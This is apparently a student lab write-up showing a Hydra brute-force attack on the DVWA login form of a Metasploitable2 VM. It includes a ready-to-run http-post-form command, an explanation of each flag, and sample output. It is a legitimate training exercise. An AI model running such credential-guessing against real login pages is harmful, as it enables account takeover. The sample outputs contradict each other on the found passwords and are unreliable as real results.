### AIM

To demonstrate an automated brute-force/password-guessing attack against a vulnerable web login (DVWA on Metasploitable2) using **Hydra** on Kali Linux, and to show how weak authentication and poor rate-limiting can be exploited. This exercise is for **authorized lab use only** (Metasploitable2 + DVWA) — do **not** run these techniques against systems you do not own or have explicit permission to test.

---

### PROCEDURE (step-by-step)

**Setup**

1. Download and import the Metasploitable2 VM (or use the provided appliance).
    
2. Configure Metasploitable2 network adapter to match Kali (e.g., Bridged or Host-only depending on setup).
    
3. Boot both Kali and Metasploitable2 VMs.
    

**Verify connectivity**

1. On Metasploitable2, login and run:
    
    ```bash
    ifconfig
    ```
    
    Note the IP (e.g., `192.168.200.232`).
    
2. From Kali, verify reachability:
    
    ```bash
    ping -c 4 192.168.200.232
    ```
    
3. Open a browser on Kali and browse to `http://192.168.200.232`. Click **DVWA** and navigate to the DVWA login page. Ensure DVWA security level is appropriate for the lab (e.g., Low) if you want easier success.
    

**Brute-force with Hydra**

1. Choose username(s) and a wordlist (example: `/usr/share/wordlists/john.lst` or `rockyou.txt`).
    
2. Run Hydra with an HTTP POST form target and the pattern that indicates a failed login (the “failure string”). Use verbose for monitoring.
    

---

### COMMANDS

**Network / Verification**

```bash
# On Metasploitable2 (get IP)
ifconfig

# From Kali (check connectivity)
ping -c 4 192.168.200.232

# Open DVWA in browser:
# http://192.168.200.232 -> click DVWA -> login page
```

**Hydra — provided example**

```bash
hydra -l admin -P /usr/share/wordlists/john.lst 192.168.200.232 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" -V
```


**Notes on form string:**

- hydra: The password cracking tool.
    
- -l admin: Sets the username to admin.
    
- -P /usr/share/wordlists/john.lst: Uses the password list from the file john.lst.
    
- 192.168.200.232: Target machine’s IP address.
    
- http-post-form: Specifies that the login form uses HTTP POST method.
    
- /dvwa/login.php: Path to the login page.
    
- username=^USER^&password=^PASS^&Login=Login: POST form data.
    
- ^USER^ and ^PASS^ are replaced by Hydra with current username and password.
    
- Login failed: Text Hydra looks for in the response to identify a failed login.
        
- V: Enables verbose mode, showing each attempt in the terminal.
    

---

### OUTPUT (sample / expected)

**Hydra verbose output (abbreviated):**

```
[DATA] attacking service http-post-form on port 80
[80][http-post-form] host: 192.168.200.232   login: admin   password: letmein
1 of 1 target completed, 1 valid password found
```

**Longer example (what you’ll see while running):**

```
Hydra v9.2 (c) 2024 by van Hauser/THC & David Maciejak - please do not use in illegal way
Hydra (http-post-form) starting at 2025-11-03 19:00:00
[80][http-post-form] host: 192.168.200.232   login: admin   password: password123
[80][http-post-form] host: 192.168.200.232   login: admin   password: 123456
1 of 1 target successfully completed, 2 valid passwords found
```

**Interpreting the output:**

- Hydra prints each valid credential it found.
    
- If using `-f`, Hydra will exit after the first success.
    
- If nothing found, Hydra will finish with “no valid password found.”
    

---

### RESULT 

Hydra successfully automated credential guessing against the DVWA login form and discovered valid credentials from the provided wordlist (in a vulnerable lab environment).

 